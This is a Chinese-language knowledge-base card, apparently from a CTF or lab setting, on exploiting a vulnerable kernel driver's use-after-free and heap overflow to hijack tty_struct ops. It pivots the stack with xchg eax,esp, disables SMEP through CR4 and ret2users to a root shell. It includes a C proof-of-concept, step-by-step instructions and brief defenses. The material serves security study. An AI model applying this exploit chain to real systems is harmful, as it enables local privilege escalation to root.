---
id: binary-pwn-kernel-ptr-array-uaf-heap-overflow-tty-struct-ops-xchg-eax-esp-pivot-rop
title: 内核驱动 ptr[40] 指针数组 UAF/堆溢出（kfree 不清空 + copy_from_user 长度不限）→ tty_struct（0x2e0，kmalloc-1024）ops 劫持：ops->ioctl 填 xchg eax,esp;ret，调用瞬间 rax=rip=被调指针，rsp 落到其低 32 位 mmap 页的 ROP 链 → 写 CR4=0x6f0 关 SMEP → ret2user → swapgs; iretq
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-ptr-array-uaf-heap-overflow-tty-struct-ops-xchg-eax-esp-pivot-rop
tags:
- kernel
- pwn
- tty-struct
- tty
- uaf
- heap-overflow
- rop
- smep
- ret2usr
- slub
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1461
  verified_at: '2026-12-21T07:14:06+08:00'
  notes: 已对照原文核对；ptr[40] 四命令 ioctl、kfree 不清空、copy_from_user 长度不限、0x2e0 实占 0x400、tty_struct ops@0x18、rax=rip + xchg eax,esp 栈迁移、CR4=0x6f0 关 SMEP ret2user 的 PoC 均与原文一致。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-ptr-array-uaf-heap-overflow-tty-struct-ops-xchg-eax-esp-pivot-rop/
draft: false
kb_aliases:
- tty_struct ops 劫持
- xchg eax,esp 栈迁移
- kmalloc-1024 tty_struct
- /dev/ptmx 喷 tty_struct
- ptr 数组 UAF 堆溢出
- fake tty_operations
- rax 等于 rip 栈转移
---

## 一句话结论

内核驱动用全局 `char *ptr[40]` 数组做 kmalloc/kfree/copy_from_user/copy_to_user 四个 ioctl：kfree 不清空 ptr（UAF）、拷贝长度不限（堆溢出）。把 0x2e0 的块（slub 实际 kmalloc-1024）释放后 `open("/dev/ptmx")` 让 `tty_struct`（0x2e0）复用，再用仍可写的 ptr 槽把 tty_struct 偏移 0x18 的 `ops` 改成用户态的伪 `tty_operations`（ioctl/close 槽填 `xchg eax,esp; ret`）；对 ptmx fd 调 ioctl 时被调函数指针在 rax（rax=rip），`xchg eax,esp` 把 rsp 换到该 gadget 低 32 位对应的 mmap 页，页首布好的 ROP 链 `pop rdi; 0x6f0 → mov cr4,rdi → 关 SMEP → ret2user get_root → swapgs; iretq → get_shell` 完成提权。

## 原理

- **驱动原语**（`ptr[40]` + `struct param {size_t len; char* buf; unsigned long idx;}` 的 ioctl 接口）：
  - cmd 5：`ptr[idx] = kmalloc(len, GFP_KERNEL)`；
  - cmd 7：`kfree(ptr[idx])` 后**不置空** → ptr[idx] 悬空（UAF）；
  - cmd 8：`copy_from_user(ptr[idx], buf, len)` **长度不限** → 堆溢出 / 悬空写；
  - cmd 9：`copy_to_user(buf, ptr[idx], len)` → 读回 / 泄露 / 校验重叠。
- **SLUB 分配尺寸**：SLUB 按 slab 向上取整，`kmalloc(0x2e0)` 实际拿 `kmalloc-1024` 的 0x400 字节块（原文打印的地址间距 0x400 可验证：…ef400、…ef800、…efc00；`/proc/slabinfo` 可看各 kmalloc-xxx）。SLUB 无 glibc 式元数据头（空闲块只存 freelist 指针）。
- **tty_struct 复用**：64 位下 `struct tty_struct` 大小 0x2e0，`open("/dev/ptmx", O_RDWR|O_NOCTTY)` 经 `tty_init_dev` 分配 → 落 kmalloc-1024。其 `const struct tty_operations *ops` 位于结构体偏移 0x18，ops 里全是函数指针（lookup/install/open/close/write/ioctl/...），用户态可触发。
- **劫持步骤**：先让 ptr 槽分配 10 个 0x2e0 块 → free 中间的 2..5 → 批量 open /dev/ptmx 让 tty_struct 占进这些槽（可用 cmd 9 读回校验前 16 字节是否为 tty_struct 头）→ 把 `ptr[i]` 前 0x20 字节里的第 4 个 qword（偏移 0x18）改成用户态 `fake_tty_operations` 地址（cmd 8 写 0x20 字节）→ 对 ptmx fd 调 ioctl 触发 `tty->ops->ioctl(tty, cmd, arg)`。
- **为什么 rax 当栈用**：该调用点把 `ops->ioctl` 的值载入 rax 后间接调用（`call rax`），进入 gadget 时 rax 恰好等于被调指针（= rip = xchg_eax_esp 的地址）；`xchg eax, esp; ret` 执行后 rsp = eax = 该地址低 32 位（`xchg_eax_esp & 0xffffffff`），而这个地址已 `mmap` 好并放了 ROP 链（`mmap_base = xchg_eax_esp & 0xffffffff`）→ 直接开始 ROP。
- **ROP**：链首 `pop rdi; ret → 0x6f0 → mov cr4, rdi; pop rbp; ret`（CR4 写 0x6f0 清 SMEP），`pop rbp` 吃掉一个填充，再 ret2user 到用户态 `get_root()`（此时 SMEP 已关）做 `commit_creds(prepare_kernel_cred(0))`，随后 `swapgs; pop rbp; ret` + `iretq` + 保存的 `user_cs/user_rflags/user_ss` 与用户栈地址组 iret 帧回用户态 `get_shell()` 起 root shell。SMEP 未关的直 ret2user 会触发 `unable to execute userspace code (SMEP?)`。
- **环境**：QEMU `-cpu kvm64,+smep`，自编 4.4.72 内核，无 KASLR（地址硬编码），无 KPTI。

## 触发条件

- 内核模块提供按用户 idx 的 kmalloc/kfree/读写接口，且 kfree 后不置空（UAF）+ 写长度不受分配大小约束（堆溢出/悬空写），普通用户可开设备。
- 目标内核用 SLUB（2.6.26+ 默认）且 `sizeof(struct tty_struct)`（0x2e0）落在可被上述分配命中的 kmalloc 缓存。
- 可访问 `/dev/ptmx`；SMEP 开启时需先关 CR4（或改走纯内核 ROP）；KASLR 关闭或已泄露内核基址；KPTI 关闭或换 trampoline。
- 存在 `xchg eax, esp; ret`（或等价栈迁移）gadget 且其低 32 位可被用户 mmap（无 mmap_min_addr 阻挡）。

## 利用步骤

1. 读驱动源码确认 `ptr[40]` 的 4 个 ioctl 语义（分配 / 释放不清空 / 无限长写 / 读回）。
2. `mmap_base = xchg_eax_esp & 0xffffffff`，`mmap(mmap_base, 0x30000, PROT_READ|WRITE|EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)`，把 ROP 链 memcpy 到 mmap_base。
3. 用 cmd 5 分配 10 个 0x2e0 块（idx 0..9）；用 cmd 7 释放 idx 2..5。
4. 批量 `open("/dev/ptmx", O_RDWR|O_NOCTTY)` 0x100 次喷 tty_struct 占窝；用 cmd 9 从 ptr[2] 读 0x20 字节确认已变成 tty_struct。
5. 用户态构造 `tty_operations` 伪表（ioctl 槽、close 槽 = xchg_eax_esp）；把读到 buf 的 [24..31] 改成伪表地址，再对 idx 2..5 各 cmd 8 写 0x20 字节覆盖 tty_struct->ops。
6. 对所有 ptmx fd 调 `ioctl(fd, 0, 0)` 触发 `ops->ioctl` → 栈迁移 → ROP 提权 → root shell。

## PoC

```c
unsigned long xchg_eax_esp = 0xFFFFFFFF81007808;   // xchg eax, esp ; ret（示例内核）
unsigned long mmap_base = xchg_eax_esp & 0xffffffff;
mmap(mmap_base, 0x30000, 7, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
unsigned long rop_chain[] = { /* pop_rdi_ret, 0x6f0, rdi_to_cr4, pad,
                                 get_root, swapgs, mmap_base, iretq,
                                 get_shell, user_cs, user_rflags,
                                 mmap_base+0x10000, user_ss */ };
memcpy(mmap_base, rop_chain, sizeof(rop_chain));

struct tty_operations *fake = malloc(sizeof(struct tty_operations));
memset(fake, 0, sizeof(struct tty_operations));
fake->ioctl = xchg_eax_esp;
fake->close = xchg_eax_esp;

struct param p = { .len = 0x2e0, .buf = malloc(0x2e0) };
for (int i = 0; i < 10; ++i) { p.idx = i; ioctl(fds[i], 5, &p); }   // kmalloc 0x2e0
for (int i = 2; i < 6; ++i) { p.idx = i; ioctl(fds[i], 7, &p); }   // free，不置空
for (int i = 0; i < 0x100; ++i) ptmx_fds[i] = open("/dev/ptmx", O_RDWR|O_NOCTTY);
p.idx = 2; p.len = 0x20; ioctl(fds[4], 9, &p);                     // 读回校验 / 泄露原 ops
*(unsigned long *)&p.buf[24] = (unsigned long)fake;                // 偏移 0x18：ops
for (int i = 2; i < 6; ++i) { p.idx = i; ioctl(fds[4], 8, &p); }   // 覆写 tty_struct->ops
for (int i = 0; i < 0x100; ++i) ioctl(ptmx_fds[i], 0, 0);          // 触发 ops->ioctl
```

`get_root()` 用户态执行 `commit_creds(prepare_kernel_cred(0))`（此时 CR4=0x6f0）；`get_shell()` 在 iret 回到用户态后 `system("/bin/sh")`。

## 变体与关联

- [[binary-pwn-kernel-babydriver-tty-struct-uaf-smep-rop]]：同 tty_struct ops 劫持 + CR4 + ret2usr，但漏洞是 babydriver 全局 buffer UAF、栈迁移用 `mov rsp,rax`；本卡是 ptr 数组驱动的 UAF/堆溢出 + `xchg eax,esp`（rax 即被调指针）迁移。
- [[binary-pwn-kernel-cve-2017-8890-uaf-xchg-eax-esp-pivot-cr4-ret2usr]]：同 `xchg eax,esp` 迁移以低 32 位 mmap 页为栈的技巧（CVE 场景）。
- [[binary-pwn-kernel-notebook-noteedit-uffd-race-tty-vtable-rop]]、[[ctf-pwn-kernel-notes-leak-uffd-fake-tty-krop]]：其它 tty_struct 伪造/虚表劫持路线。
- [[binary-pwn-kernel-babydriver-cred-struct-uaf-hijack]]：同类 ptr 悬空的另一条数据路线：fork 让 cred 复用 0xa8 块并写零（本卡是其控制流路线）。
- [[binary-pwn-kernel-kqueue-maxentries-intwrap-seqops-ret2usr]] 等 seq_operations 堆喷路线可作 tty_struct 的替代 victim。
- 变体：用堆溢出（cmd 8 超长写相邻块）代替 UAF 改写 tty_struct；用 `mov rsp,rax`、`push rsi; pop rsp` 等其它栈迁移 gadget；SMEP 关闭时可直接 ret2user。

## 检测与防御

- 驱动修复：kfree 后 `ptr[idx]=NULL`；校验 `idx < 40`；cmd 8 的 len 不得超过 `ptr[idx]` 的分配大小；分配时记录每槽长度。
- 内核加固：KASLR、SMEP、SMAP（用户态伪 ops 表会因 SMAP 读不了）、KPTI、`CONFIG_SLAB_FREELIST_RANDOM/HARDENED`、`CONFIG_HARDENED_USERCOPY`；限制 `/dev/ptmx` 与设备节点权限。
- 检测：普通进程大量 open("/dev/ptmx") + 对设备反复 ioctl(5/7/8/9) 的地址探测特征；内核 oops `unable to execute userspace code (SMEP?)`；ptmx fd 上异常的 ioctl(0,0)。
